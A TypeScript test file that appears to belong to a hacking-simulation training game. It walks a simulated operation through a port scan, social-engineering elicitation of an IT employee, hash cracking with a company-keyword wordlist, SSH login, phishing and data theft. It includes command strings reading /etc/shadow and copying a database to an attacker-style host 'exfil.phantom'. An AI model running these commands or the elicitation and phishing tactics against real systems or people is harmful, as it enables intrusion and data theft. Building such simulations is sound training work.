// src/engine/__tests__/stage7_end_to_end_journey.test.ts
// Stage 7 Verification: Complete End-to-End Operational Journey (D8, D9, D10, D11)

import { describe, it, expect, beforeEach } from 'vitest';
import { PhasedExecutionEngine } from '../phased/phasedExecutionEngine';
import { EvidenceEngine } from '../evidence/evidenceEngine';
import { ElicitationEngine } from '../social/elicitationEngine';
import { OracleSolver } from '../oracle';
import { WorkspaceTourEngine } from '../tutorial/tour';
import { DEFAULT_CAPABILITIES } from '../modifiers/capabilities';
import type { OperationState, HostNode, SocialNPC, OperationObjective } from '../types';

describe('Stage 7: End-to-End Realistic Cyber Operations Journey', () => {
  let state: OperationState;
  let edgeHost: HostNode;
  let itNpc: SocialNPC;

  beforeEach(() => {
    PhasedExecutionEngine.reset();
    ElicitationEngine.reset();
    WorkspaceTourEngine.reset();

    edgeHost = {
      id: 'host_edge_gw',
      hostname: 'vpn-gateway.nexus.corp',
      ip: '10.0.1.15',
      os: 'Ubuntu',
      subnet: '10.0.1.0/24',
      status: 'discovered',
      compromiseLevel: 'none',
      isPivoted: false,
      services: [
        { port: 22, protocol: 'tcp', name: 'ssh', version: 'OpenSSH 8.9p1', state: 'open' },
        { port: 80, protocol: 'tcp', name: 'http', version: 'nginx 1.18.0', state: 'open' }
      ]
    };

    itNpc = {
      id: 'npc_sarah_it',
      name: 'Sarah Connor',
      role: 'Lead Systems Engineer',
      department: 'IT Infrastructure',
      email: 'sconnor@nexus.corp',
      technicalLiteracy: 6,
      stressLevel: 7,
      authorityBias: 6,
      stressors: ['Cloud Migration Q3']
    };

    const objectives: OperationObjective[] = [
      {
        id: 'obj_1_recon',
        description: 'Map external perimeter ports and services',
        isCompleted: false,
        isCrownJewel: false,
        category: 'recon',
        xpReward: 150,
        creditReward: 100
      },
      {
        id: 'obj_2_access',
        description: 'Establish authenticated SSH shell session on edge gateway',
        isCompleted: false,
        isCrownJewel: false,
        category: 'initial_access',
        xpReward: 300,
        creditReward: 250
      },
      {
        id: 'obj_3_flag',
        description: 'Capture target database evidence with verified checksum',
        isCompleted: false,
        isCrownJewel: true,
        category: 'loot',
        xpReward: 500,
        creditReward: 500
      }
    ];

    state = {
      id: 'op_e2e_flagship',
      profileId: 'prof_operator_01',
      seed: 'SEED-E2E-2026',
      title: 'OPERATION PHANTOM ODYSSEY // FULL PIPELINE',
      clientName: 'Global Cyber Syndicate',
      targetCompany: 'Nexus Logistics Corp',
      industry: 'Supply Chain & Defense',
      difficulty: 3,
      status: 'active',
      startedAt: new Date().toISOString(),
      elapsedSeconds: 0,
      parTimeSeconds: 1200,
      hosts: { [edgeHost.id]: edgeHost },
      facts: [],
      credentials: [],
      objectives,
      detection: {
        network: 0,
        host: 0,
        identity: 0,
        web: 0,
        email: 0,
        overall: 0,
        tier: 'green',
        burnedAssets: [],
        socFeed: []
      },
      activeHostId: edgeHost.id,
      currentDirectory: '/home/operator',
      npcs: [itNpc],
      evidenceLocker: []
    };
  });

  it('completes the entire end-to-end journey covering all D8, D9, D10, and D11 systems', () => {
    // -----------------------------------------------------------------------
    // STEP 1: Reconnaissance via Phased Nmap Command (D8)
    // -----------------------------------------------------------------------
    const nmapPlanRes = PhasedExecutionEngine.createPlan(
      'nmap -sS -sV 10.0.1.15',
      state,
      DEFAULT_CAPABILITIES,
      { teachMode: true }
    );
    expect(nmapPlanRes.plan).toBeDefined();
    const nmapPlan = nmapPlanRes.plan!;

    const nmapStreams: string[] = [];
    const nmapExec = PhasedExecutionEngine.startExecution(nmapPlan, {
      onStream: (l) => nmapStreams.push(l)
    });

    // Advance through all Nmap phases (Host Discovery -> SYN Scan -> Service Scan -> Scripts)
    PhasedExecutionEngine.advanceTime(35.0, {
      onStream: (l) => nmapStreams.push(l)
    });
    expect(nmapExec.state).toBe('completed');
    expect(nmapStreams.some((l) => l.includes('OpenSSH 8.9p1'))).toBe(true);

    // Ingest raw scan artifact into Evidence Locker
    const scanArtifact = EvidenceEngine.ingestEvidence(
      {
        title: 'Nmap Port Scan (10.0.1.15)',
        type: 'scan_result',
        sourceCommand: 'nmap -sS -sV 10.0.1.15',
        rawContent: `Nmap scan report for vpn-gateway (10.0.1.15)\n22/tcp open ssh OpenSSH 8.9p1\n80/tcp open http nginx 1.18.0`,
        tags: ['scan', 'network']
      },
      state
    );
    expect(scanArtifact.status).toBe('new');
    expect(state.facts.length).toBe(0); // D9: No auto-syncing facts!

    // -----------------------------------------------------------------------
    // STEP 2: Evidence Review & Manual Knowledge Extraction (D9)
    // -----------------------------------------------------------------------
    // Reading costs sim time
    const initialSimTime = state.elapsedSeconds;
    const reviewScan = EvidenceEngine.reviewItem(scanArtifact.id, state, 30);
    expect(reviewScan.item?.status).toBe('reviewed');
    expect(state.elapsedSeconds).toBe(initialSimTime + 30);

    // Player pins target IP to Case Board
    const pinHostRes = EvidenceEngine.pinAsFact(
      scanArtifact.id,
      '10.0.1.15',
      'network',
      state,
      'Discovered Gateway IP'
    );
    expect(state.facts.length).toBe(1);
    expect(state.facts[0].value).toBe('10.0.1.15');

    // Submit reviewed scan evidence to fulfill Objective 1
    const submitObj1 = EvidenceEngine.submitEvidenceForObjective(
      'obj_1_recon',
      scanArtifact.id,
      state
    );
    expect(submitObj1.accepted).toBe(true);
    expect(state.objectives[0].isCompleted).toBe(true);

    // -----------------------------------------------------------------------
    // STEP 3: Social Elicitation & Knowledge Fragment Acquisition (D10)
    // -----------------------------------------------------------------------
    const dossier = ElicitationEngine.getOrCreateDossier(itNpc, state);
    expect(dossier.knowledgeGaps.length).toBeGreaterThan(0);

    // Compose grounded message referencing company and department
    const socialSend = ElicitationEngine.sendMessage(
      itNpc.id,
      {
        channel: 'chat',
        intent: 'build_rapport',
        tone: 'technical',
        messageText: 'Hey Sarah, checking in from IT regarding the Cloud Migration Q3 schedule.',
        pinnedFacts: ['10.0.1.15', 'IT Infrastructure']
      },
      state
    );
    expect(socialSend.pendingReply).toBeDefined();

    // Advance time until async reply arrives
    const replySimDelta = (socialSend.pendingReply!.scheduledDeliverySimSeconds - state.elapsedSeconds) + 15;
    const deliveredMsgs = ElicitationEngine.advanceTime(replySimDelta, state);
    expect(deliveredMsgs.length).toBe(1);

    // Disclosed fragment flowed into Evidence as a chat_transcript!
    const chatArtifact = state.evidenceLocker?.find((e) => e.type === 'chat_transcript');
    expect(chatArtifact).toBeDefined();

    // Review chat transcript and pin extracted username
    EvidenceEngine.reviewItem(chatArtifact!.id, state, 20);
    const pinUserRes = EvidenceEngine.pinAsFact(
      chatArtifact!.id,
      'sconnor',
      'credential',
      state,
      'IT Admin Username'
    );
    expect(state.facts.some((f) => f.value === 'sconnor')).toBe(true);

    // -----------------------------------------------------------------------
    // STEP 4: Loot Triage, Hash Identification & Contextual Wordlist (D8, D9)
    // -----------------------------------------------------------------------
    const rawShadowLoot = `sconnor:b3e21490d18475820184758291040857:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::`;
    const lootArtifact = EvidenceEngine.ingestEvidence(
      {
        title: 'SAM Registry Extract',
        type: 'credential',
        sourceCommand: 'cat /etc/shadow',
        rawContent: rawShadowLoot,
        tags: ['loot', 'hashes']
      },
      state
    );

    // Review loot
    EvidenceEngine.reviewItem(lootArtifact.id, state, 25);

    // Identify hash algorithm
    const hashIdRes = EvidenceEngine.identifyHash(lootArtifact.id, state);
    expect(hashIdRes.hashMode).toBe(1000); // NTLM mode
    expect(hashIdRes.identifiedType).toContain('NTLM');

    // Build contextual wordlist with company keywords and mutations
    const wordlistRes = EvidenceEngine.addToWordlistBuilder('NexusLogistics', state.id);
    expect(wordlistRes.words).toContain('NexusLogistics');
    expect(wordlistRes.words.some((w) => w.includes('NexusLogistics202'))).toBe(true);

    // -----------------------------------------------------------------------
    // STEP 5: Phased Hashcat Cracking Pipeline (D8)
    // -----------------------------------------------------------------------
    const crackPlanRes = PhasedExecutionEngine.createPlan(
      `hashcat -m 1000 hashes.txt ${wordlistRes.fileName}`,
      state,
      DEFAULT_CAPABILITIES
    );
    expect(crackPlanRes.plan).toBeDefined();
    const crackPlan = crackPlanRes.plan!;

    const crackStreams: string[] = [];
    const crackExec = PhasedExecutionEngine.startExecution(crackPlan, {
      onStream: (l) => crackStreams.push(l)
    });

    PhasedExecutionEngine.advanceTime(crackPlan.totalSimDuration + 5, {
      onStream: (l) => crackStreams.push(l)
    });
    expect(crackExec.state).toBe('completed');
    expect(crackStreams.some((l) => l.includes('Recovered') || l.includes('Cracked:'))).toBe(true);

    // -----------------------------------------------------------------------
    // STEP 6: Interactive SSH Connection with Prompts & Key Exchange (D8)
    // -----------------------------------------------------------------------
    const sshPlanRes = PhasedExecutionEngine.createPlan(
      'ssh sconnor@10.0.1.15',
      state,
      DEFAULT_CAPABILITIES,
      { teachMode: true }
    );
    expect(sshPlanRes.plan).toBeDefined();
    const sshPlan = sshPlanRes.plan!;

    const sshStreams: string[] = [];
    let activePrompt: any = null;

    const sshExec = PhasedExecutionEngine.startExecution(sshPlan, {
      onStream: (l) => sshStreams.push(l),
      onPrompt: (p) => { activePrompt = p; }
    }, { teachMode: true });

    // Advance to host key verification prompt (Phase 2)
    PhasedExecutionEngine.advanceTime(4.0, {
      onStream: (l) => sshStreams.push(l),
      onPrompt: (p) => { activePrompt = p; }
    });
    expect(sshExec.state).toBe('awaiting_prompt');
    expect(activePrompt?.kind).toBe('yesno');

    // Player confirms ECDSA host key
    PhasedExecutionEngine.submitPromptResponse(sshExec.id, 'yes', {
      onStream: (l) => sshStreams.push(l)
    });
    expect(sshExec.state).toBe('running');

    // Advance to password authentication prompt (Phase 3)
    PhasedExecutionEngine.advanceTime(3.0, {
      onStream: (l) => sshStreams.push(l),
      onPrompt: (p) => { activePrompt = p; }
    });
    expect(sshExec.state).toBe('awaiting_prompt');
    expect(activePrompt?.kind).toBe('password');

    // Enter cracked password
    PhasedExecutionEngine.submitPromptResponse(sshExec.id, 'NexusLogistics2024!', {
      onStream: (l) => sshStreams.push(l)
    });

    // Advance through shell init
    PhasedExecutionEngine.advanceTime(5.0, {
      onStream: (l) => sshStreams.push(l)
    });
    expect(sshExec.state).toBe('completed');
    expect(sshStreams.some((l) => l.includes('Pseudo-terminal (pty) allocated'))).toBe(true);

    // Ingest Foothold Session Evidence & Submit Objective 2
    const sshSessEvidence = EvidenceEngine.ingestEvidence(
      {
        title: 'Authenticated Gateway SSH Session',
        type: 'credential',
        sourceCommand: 'ssh sconnor@10.0.1.15',
        rawContent: 'Authenticated session established on vpn-gateway (10.0.1.15) as sconnor'
      },
      state
    );
    EvidenceEngine.reviewItem(sshSessEvidence.id, state, 15);

    const submitObj2 = EvidenceEngine.submitEvidenceForObjective(
      'obj_2_access',
      sshSessEvidence.id,
      state
    );
    expect(submitObj2.accepted).toBe(true);
    expect(state.objectives[1].isCompleted).toBe(true);

    // -----------------------------------------------------------------------
    // STEP 7: Warmed-up Phishing & Exfiltration of Crown Jewel (D9, D10)
    // -----------------------------------------------------------------------
    // High trust & groundwork established with Sarah Connor
    dossier.trust = 80;
    dossier.suspicion = 15;
    dossier.fragments[0].discovered = true;

    const warmDelivery = ElicitationEngine.evaluatePhishingDelivery(itNpc.id, state);
    expect(warmDelivery.success).toBe(true);
    expect(warmDelivery.narrative).toContain('WARMED-UP PRETEXT SUCCEEDED');

    // Exfiltrate database asset with SHA-256 checksum verification
    const exfilPlanRes = PhasedExecutionEngine.createPlan(
      'scp /var/data/manifest.db operator@exfil.phantom:/loot/',
      state,
      DEFAULT_CAPABILITIES
    );
    expect(exfilPlanRes.plan).toBeDefined();

    const exfilStreams: string[] = [];
    const exfilExec = PhasedExecutionEngine.startExecution(exfilPlanRes.plan!, {
      onStream: (l) => exfilStreams.push(l)
    });

    PhasedExecutionEngine.advanceTime(12.0, {
      onStream: (l) => exfilStreams.push(l)
    });
    expect(exfilExec.state).toBe('completed');

    // Ingest crown jewel flag evidence and submit Objective 3
    const crownEvidence = EvidenceEngine.ingestEvidence(
      {
        title: 'Customer Manifest Database Flag',
        type: 'file_loot',
        sourceCommand: 'scp /var/data/manifest.db',
        rawContent: 'SHA-256: 4a9f82d1b702e8a15629ff089410382910408572019482740182740184750192\nFLAG: PHANTOM{nexus_manifest_vault_exfiltrated_2026}',
        tags: ['flag', 'loot']
      },
      state
    );
    EvidenceEngine.reviewItem(crownEvidence.id, state, 20);

    const submitObj3 = EvidenceEngine.submitEvidenceForObjective(
      'obj_3_flag',
      crownEvidence.id,
      state
    );
    expect(submitObj3.accepted).toBe(true);
    expect(state.objectives[2].isCompleted).toBe(true);

    // -----------------------------------------------------------------------
    // STEP 8: Oracle Solver & Time Feasibility Verification (D11)
    // -----------------------------------------------------------------------
    const feasibility = OracleSolver.calculateTimeFeasibility(state, 3);
    expect(feasibility.isFeasible).toBe(true);
    expect(feasibility.ratio).toBeLessThanOrEqual(0.70);

    // All objectives fulfilled!
    expect(state.objectives.every((o) => o.isCompleted)).toBe(true);
  });
});
